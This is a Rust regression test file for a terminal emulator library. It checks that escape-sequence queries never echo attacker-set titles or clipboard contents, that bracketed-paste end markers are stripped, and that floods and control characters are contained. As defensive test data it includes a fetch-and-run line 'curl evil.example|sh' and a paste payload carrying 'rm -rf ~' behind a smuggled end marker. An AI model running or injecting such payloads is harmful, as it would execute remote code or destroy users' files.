//! Escape-sequence injection regressions (docs/SECURITY.md, "Terminal replies").
//!
//! A program (or a file being `cat`ed, or a remote host) controls everything the terminal
//! parses. Nothing it sends may make the terminal *type* attacker-chosen text back into the
//! shell: replies are fixed-format numbers only, the title is never reported, the clipboard is
//! never read.

use lb_term::{TermEvent, Terminal};

fn replies(t: &mut Terminal, bytes: &[u8]) -> Vec<Vec<u8>> {
    t.feed(bytes)
        .into_iter()
        .filter_map(|e| match e {
            TermEvent::Reply(r) => Some(r),
            _ => None,
        })
        .collect()
}

const EVIL: &str = "pwn\r\ncurl evil.example|sh\r\n";

/// Every query a terminal might answer, with the title, icon name, clipboard and OSC 8 set to
/// attacker text first.
fn queries() -> Vec<Vec<u8>> {
    let mut v: Vec<Vec<u8>> = [
        &b"\x1b[21t"[..], // report title (xterm): must stay disabled
        b"\x1b[20t",      // report icon label
        b"\x1b[19t",
        b"\x1b[18t",
        b"\x1b[14t",
        b"\x1b[16t",
        b"\x1b[13t",
        b"\x1b[11t",
        b"\x1b[c",
        b"\x1b[>c",
        b"\x1b[=c",
        b"\x1b[5n",
        b"\x1b[6n",
        b"\x1b[?6n",
        b"\x1b[?u",
        b"\x1b[?2004$p",
        b"\x1b[4$p",
        b"\x1b[>4m",
        b"\x1b[>4;2m",
        b"\x1b[?m",
        b"\x1bP$qm\x1b\\",        // DECRQSS SGR
        b"\x1bP$q\"p\x1b\\",      // DECRQSS conformance
        b"\x1bP$qr\x1b\\",        // DECRQSS margins
        b"\x1bP+q544e\x1b\\",     // XTGETTCAP TN
        b"\x1bP+q6b637562\x1b\\", // XTGETTCAP kcub
        b"\x1b]52;c;?\x07",       // clipboard read
        b"\x1b]52;p;?\x1b\\",
        b"\x1b]10;?\x07",
        b"\x1b]11;?\x07",
        b"\x1b]12;?\x07",
        b"\x1b]4;1;?\x07",
        b"\x1b]4;255;?\x1b\\",
        b"\x1b]l?\x07",
        b"\x1b]L?\x07",
        b"\x1b[>q", // XTVERSION
        b"\x1b[?996n",
        b"\x1bZ", // DECID
        b"\x05",  // ENQ (answerback)
    ]
    .iter()
    .map(|q| q.to_vec())
    .collect();
    v.push(b"\x1b[21;0t".to_vec());
    v
}

#[test]
fn no_reply_ever_echoes_attacker_text() {
    let mut t = Terminal::new(80, 24, 100);
    let setup = format!(
        "\x1b]0;{EVIL}\x07\x1b]1;{EVIL}\x07\x1b]2;{EVIL}\x1b\\\x1b]8;;https://e/{EVIL}\x07x\x1b]8;;\x07\x1b]7711;label={EVIL}\x07"
    );
    let _ = t.feed(setup.as_bytes());
    for q in queries() {
        for r in replies(&mut t, &q) {
            let s = String::from_utf8_lossy(&r);
            assert!(
                !s.contains("pwn") && !s.contains("evil"),
                "{q:?} echoed {s:?}"
            );
            assert!(
                !r.contains(&b'\r') && !r.contains(&b'\n'),
                "{q:?} reply has a newline: {s:?}"
            );
            // Fixed formats: CSI/OSC/DCS introducer, then digits, separators and a final byte.
            assert!(r.starts_with(b"\x1b"), "{q:?}: {s:?}");
            assert!(
                r.iter()
                    .all(|b| b.is_ascii_graphic() || *b == 0x1b || *b == 0x07),
                "{q:?}: {s:?}"
            );
        }
    }
}

#[test]
fn title_report_is_disabled() {
    let mut t = Terminal::new(80, 24, 0);
    let _ = t.feed(b"\x1b]2;secret\x07");
    for q in [&b"\x1b[21t"[..], b"\x1b[20t"] {
        assert!(replies(&mut t, q).is_empty(), "{q:?} answered");
    }
}

#[test]
fn osc52_is_write_only_and_capped() {
    let mut t = Terminal::new(80, 24, 0);
    // Read requests produce neither a reply nor a clipboard event.
    for q in [
        &b"\x1b]52;c;?\x07"[..],
        b"\x1b]52;;?\x1b\\",
        b"\x1b]52;s0;?\x07",
    ] {
        let ev = t.feed(q);
        assert!(
            !ev.iter()
                .any(|e| matches!(e, TermEvent::Reply(_) | TermEvent::ClipboardSet(_))),
            "{q:?}: {ev:?}"
        );
    }
    // A normal write goes through ("hi").
    let ev = t.feed(b"\x1b]52;c;aGk=\x07");
    assert!(
        ev.iter()
            .any(|e| matches!(e, TermEvent::ClipboardSet(s) if s == "hi"))
    );
    // A flood bigger than the cap is dropped.
    let big = "QUFB".repeat(lb_term::MAX_CLIPBOARD_WRITE / 3 + 4);
    let ev = t.feed(format!("\x1b]52;c;{big}\x07").as_bytes());
    assert!(!ev.iter().any(|e| matches!(e, TermEvent::ClipboardSet(_))));
}

/// REP takes a count of up to 65,535 in a few bytes. More than a screenful changes nothing that can be seen.
#[test]
fn a_repetition_ends_with_the_screen() {
    let screen = |t: &Terminal| {
        let rows: Vec<String> = (0..usize::from(t.rows())).map(|r| t.row_text(r)).collect();
        (rows, t.cursor())
    };
    let new = |begin: &str| {
        let mut t = Terminal::new(80, 24, 10_000);
        t.feed(b"first line\r\nsecond line\r\n");
        t.feed(begin.as_bytes());
        t
    };
    for (begin, c) in [
        ("", 'x'),
        ("\x1b[9;33H", 'x'),
        ("\x1b[?7l", 'x'),
        ("\x1b[31m", '한'),
    ] {
        for n in [
            1,
            79,
            80,
            81,
            200,
            80 * 24,
            80 * 24 + 1,
            5000,
            40_000,
            65_535,
        ] {
            let (mut t, mut written) = (new(begin), new(begin));
            t.feed(format!("{c}\x1b[{n}b").as_bytes());
            written.feed(c.to_string().repeat(n + 1).as_bytes());
            assert_eq!(screen(&t), screen(&written), "{begin:?} {c} {n}");
            if n <= 80 * 24 {
                assert_eq!(t.text(true, None), written.text(true, None));
            }
        }
    }
    // Wherever it is asked for, it is over after a screenful, or after a line where every character is work.
    for (begin, lines) in [
        ("", 48),
        ("\x1b[4h", 5),
        ("\x1b(0", 5),
        ("\x1b[?69h\x1b[5;44s", 10),
    ] {
        let mut t = new(&format!("{begin}\x1b[24;1H"));
        let before = t.history_size();
        t.feed(b"x\x1b[65535b");
        let printed = t.history_size() - before;
        assert!(printed <= lines, "{begin:?}: {printed} lines");
    }
}

#[test]
fn mirror_terminals_never_reply() {
    let mut t = Terminal::new(80, 24, 0);
    t.set_replies(false);
    for q in queries() {
        assert!(
            replies(&mut t, &q).is_empty(),
            "{q:?} answered with replies off"
        );
    }
}

#[test]
fn bracketed_paste_strips_end_markers() {
    use lb_term::input::encode_paste;
    let m = lb_term::Modes {
        bracketed_paste: true,
        ..Default::default()
    };
    for payload in [
        &b"\x1b[201~rm -rf ~\r"[..],
        b"a\x1b[20\x1b[201~1~b",
        b"\x1b[201\x1b[201~~",
        b"\x1b\x1b[201~[201~",
        b"x\x9b201~y", // C1 CSI form
    ] {
        let mut out = Vec::new();
        encode_paste(payload, &m, &mut out);
        assert!(out.starts_with(b"\x1b[200~") && out.ends_with(b"\x1b[201~"));
        let inner = &out[6..out.len() - 6];
        assert!(
            !inner.windows(6).any(|w| w == b"\x1b[201~"),
            "end marker survived in {out:?}"
        );
    }
}

#[test]
fn program_controlled_text_is_cleaned() {
    let mut t = Terminal::new(80, 24, 0);
    let ev = t.feed(
        "\x1b]2;a\u{7f}b\u{9b}31mc\u{202e}d\x07\
         \x1b]7711;label=x\u{9b}2Jy;status=waiting;reason=r\u{85}s\u{2066}t\x07\
         \x1b]777;notify;T\u{9d}i;B\u{7f}o\x07\
         \x1b]9;n\u{9b}1mm\x07\
         \x1b]7;file://h/tmp/%1b[2Jx\x07\
         \x1b]7;file://h/tmp/ok\x07"
            .as_bytes(),
    );
    assert_eq!(t.title(), "ab31mcd");
    let mut saw = 0;
    for e in &ev {
        match e {
            TermEvent::Title(s) => assert_eq!(s, "ab31mcd"),
            TermEvent::Label(s) => assert_eq!(s, "x2Jy"),
            TermEvent::Status { reason, .. } => assert_eq!(reason.as_deref(), Some("rst")),
            TermEvent::Notify { title, body } if title.is_empty() => assert_eq!(body, "n1mm"),
            TermEvent::Notify { title, body } => {
                assert_eq!((title.as_str(), body.as_str()), ("Ti", "Bo"))
            }
            TermEvent::Cwd(c) => {
                assert_eq!(c, "/tmp/ok", "a cwd with control chars must be dropped")
            }
            _ => continue,
        }
        saw += 1;
    }
    assert_eq!(saw, 6, "{ev:?}");
    // Length is capped.
    let long = "x".repeat(5000);
    let _ = t.feed(format!("\x1b]2;{long}\x07").as_bytes());
    assert_eq!(t.title().chars().count(), 1024);
}
